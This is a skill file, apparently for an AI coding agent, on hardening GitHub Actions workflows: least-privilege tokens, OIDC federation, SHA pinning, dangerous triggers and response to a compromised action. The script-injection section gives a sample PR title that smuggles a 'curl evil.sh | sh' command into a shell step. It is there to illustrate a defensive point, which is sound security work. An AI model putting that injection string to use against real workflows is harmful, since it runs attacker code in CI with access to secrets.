---
name: github-actions-security
description: Hardens GitHub Actions workflows against supply-chain and privilege attacks - least-privilege GITHUB_TOKEN permissions, OIDC federation to AWS, GCP and Azure instead of stored keys, full-SHA action pinning, script injection through github.event fields, pull_request_target and workflow_run traps, cache and artifact poisoning, and self-hosted runner exposure. Use when auditing .github/workflows, replacing long-lived cloud keys in CI, reviewing a workflow that handles fork PRs, or responding to a compromised third-party action.
license: MIT
---

# GitHub Actions security

A hardened workflow runs with a read-only token unless a job proves it needs more, holds no
long-lived cloud credentials, references every third-party action by full commit SHA, and
never lets text from a pull request, issue or branch name reach a shell. Untrusted code
(fork PRs) and privileged context (secrets, write tokens) never meet in the same job.

## Inspect first

1. List workflows and triggers: `rg -n "^on:|pull_request_target|workflow_run|issue_comment" .github/workflows`.
2. Run the bundled audit (offline, standard library only):
   `python3 scripts/audit_workflows.py .github/workflows` - flags unpinned actions, missing
   `permissions`, `${{ github.event.* }}` inside `run:`, risky triggers that check out PR code,
   `secrets: inherit`, and `persist-credentials` left on.
3. If available, also run `actionlint` and `zizmor .github/workflows` (zizmor is a dedicated
   Actions security linter; installing either may need network approval).
4. Check repo and org settings the YAML cannot show (ask the user or use `gh api`):
   default workflow permissions (should be read), "Allow GitHub Actions to create and approve
   pull requests" (off unless needed), fork PR approval policy, allowed-actions policy,
   environment protection rules, and whether self-hosted runners serve public repos.
5. Read `AGENTS.md` for the deploy targets and which jobs genuinely publish or push.

## Token permissions

Set an empty or read-only default at the top, then grant per job:

```yaml
permissions: {}            # workflow default: nothing

jobs:
  test:
    permissions:
      contents: read
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          persist-credentials: false
      - run: npm ci && npm test

  release:
    needs: test
    if: github.ref == 'refs/heads/main'
    permissions:
      contents: write      # create tag and release
      id-token: write      # OIDC for provenance or cloud auth
    runs-on: ubuntu-latest
    environment: production
    steps: [...]
```

| Job needs to | Grant |
|---|---|
| Check out code | `contents: read` |
| Comment on PR | `pull-requests: write` (and nothing else) |
| Push tags, create releases | `contents: write` |
| Push images to GHCR | `packages: write` |
| OIDC to a cloud, npm/PyPI trusted publishing, attestations | `id-token: write` (+ `attestations: write` for attestations) |
| Upload SARIF | `security-events: write` |

Any permission not listed in a job-level `permissions` block becomes `none`. Never use
`permissions: write-all`.

## OIDC instead of stored cloud keys

Replace `AWS_ACCESS_KEY_ID`-style secrets with short-lived federated credentials. The trust
policy is the security boundary: scope it to repo plus branch or environment, never to the
whole org.

```yaml
      - uses: aws-actions/configure-aws-credentials@<sha> # v4
        with:
          role-to-assume: arn:aws:iam::123456789012:role/gha-deploy-prod
          aws-region: eu-west-1
```

AWS IAM trust policy condition (exact match, not a wildcard on the repo owner):

```json
"Condition": {
  "StringEquals": {
    "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
    "token.actions.githubusercontent.com:sub": "repo:acme/api:environment:production"
  }
}
```

- `sub` formats: `repo:OWNER/REPO:ref:refs/heads/main`, `repo:OWNER/REPO:environment:NAME`,
  `repo:OWNER/REPO:pull_request`. Using the environment form ties cloud access to the
  environment's reviewers and branch rules.
- GCP: `google-github-actions/auth` with `workload_identity_provider`; restrict the provider
  with an attribute condition on `assertion.repository` and `assertion.ref`.
- Azure: `azure/login` with a federated credential whose subject matches the same format.
- After migrating, delete the old static keys in the cloud console and the repo secrets. Ask
  the user before deleting anything.

## Pin actions

- Pin third-party actions to a full 40-character SHA with the version in a comment. Tags are
  mutable; the March 2025 `tj-actions/changed-files` compromise rewrote tags to exfiltrate
  secrets from thousands of repos.
- Resolve a tag to its SHA: `gh api repos/OWNER/REPO/commits/v4.2.2 --jq .sha` (network).
- Keep pins fresh with Dependabot (`package-ecosystem: github-actions`); it updates SHA pins
  and the version comment together.
- Org admins can restrict allowed actions and require SHA pinning in the Actions policy;
  recommend it when the user owns the org settings.
- Prefer actions from GitHub, the cloud vendor, or a verified creator. For a small action, a
  few lines of `run:` script you own beats a dependency.
- Docker-based actions referencing `docker://image:tag` should also pin by digest.

## Script injection

`${{ }}` expressions are substituted into the script text before the shell runs. A PR titled
`a"; curl evil.sh | sh; echo "` executes.

```yaml
# Vulnerable
- run: echo "Title: ${{ github.event.pull_request.title }}"

# Safe: pass through env, quote the variable
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: echo "Title: $PR_TITLE"
```

Attacker-controlled fields include: issue and PR `title` and `body`, comment `body`,
`head_ref`, `github.head_ref`, commit messages, author names and emails, review bodies,
page names in wiki events, and any `inputs` on `workflow_dispatch` from users with write
access. The same rule applies to `actions/github-script` - read from `context` or `env`
inside the script, never splice `${{ }}` into JavaScript.

## Dangerous triggers

| Trigger | Risk | Rule |
|---|---|---|
| `pull_request` from a fork | Runs fork code with read token, no secrets | Safe default for building PRs |
| `pull_request_target` | Runs in base repo context with secrets and write token | Never check out or execute the PR head. Use only for labelling or commenting from trusted metadata |
| `workflow_run` | Privileged follow-up to an untrusted run | Treat downloaded artifacts as untrusted data: never execute them, validate before use |
| `issue_comment` | Any commenter can trigger | Check `author_association` is OWNER/MEMBER/COLLABORATOR before privileged steps |

If a privileged job must use PR output (for example, post coverage), split it: the
`pull_request` job uploads a plain data artifact; the `workflow_run` job downloads it into a
temp directory, parses it as data, and posts the comment.

## Caches, artifacts and runners

- Caches written by a PR-triggered run on a fork are scoped to that PR, but caches written
  in a privileged run that executed untrusted code can poison `main`. Never restore a cache
  in a release job that untrusted code could have written; release jobs build clean.
- Do not upload `.git`, `.env` or the `~/.npmrc` written by setup actions as artifacts.
- Self-hosted runners on public repos let any fork PR run code on your machine. Use
  GitHub-hosted or ephemeral (just-in-time, one job per VM) runners, and never persistent
  runners with cloud credentials on disk.
- `secrets: inherit` on reusable workflow calls passes every secret; list the ones needed.
- `GITHUB_TOKEN` cannot be scoped below the job; split jobs so the write-token job runs no
  third-party build tooling.

## Deploy gates

- Put production deploys behind an `environment` with required reviewers and a deployment
  branch rule of `main` (or protected tags). Environment secrets are only exposed to jobs
  that reference that environment.
- Do not change repo or org settings, delete secrets, or force-push pin updates yourself;
  propose the change and wait for the user to confirm.

## Responding to a compromised action

- [ ] Identify every workflow and repo using it: `gh search code "uses: OWNER/ACTION" --owner ORG` (network)
- [ ] Find runs in the exposure window and read their logs for dumped secrets
- [ ] Rotate every secret those jobs could read (see `secrets-management`); revoking is the
      priority, cleanup comes after
- [ ] Pin to a known-good SHA or remove the action
- [ ] Add the audit script or zizmor to CI so drift is caught

## Verification

- Re-run `python3 scripts/audit_workflows.py .github/workflows`; it exits 0 when no findings remain.
- `actionlint` passes.
- Open a test PR from a fork (or ask the user to) and confirm: privileged jobs do not run, no
  secret appears in logs, and the OIDC role refuses a token from a non-matching branch
  (`aws sts get-caller-identity` fails there).

## Output template

```markdown
## Actions security review: <repo>
| Severity | File:line | Finding | Fix |
|---|---|---|---|
| critical | ci.yml:14 | pull_request_target checks out PR head with secrets | split into pull_request + workflow_run |
| high | deploy.yml:30 | static AWS keys | OIDC role scoped to environment:production |
| medium | *.yml | 12 actions pinned to tags | pin SHAs, enable Dependabot |
Settings to change (user action): <list>
Secrets to rotate: <list or none>
```

## Gotchas

- `permissions` at job level replaces, not merges with, the workflow default.
- `actions/checkout` stores the token in `.git/config` unless `persist-credentials: false`;
  any later step or uploaded artifact can read it.
- A SHA from a fork of the action repo looks valid; confirm the commit belongs to the
  upstream repo.
- Masking only hides exact secret strings; base64 or JSON-wrapped secrets print in clear.
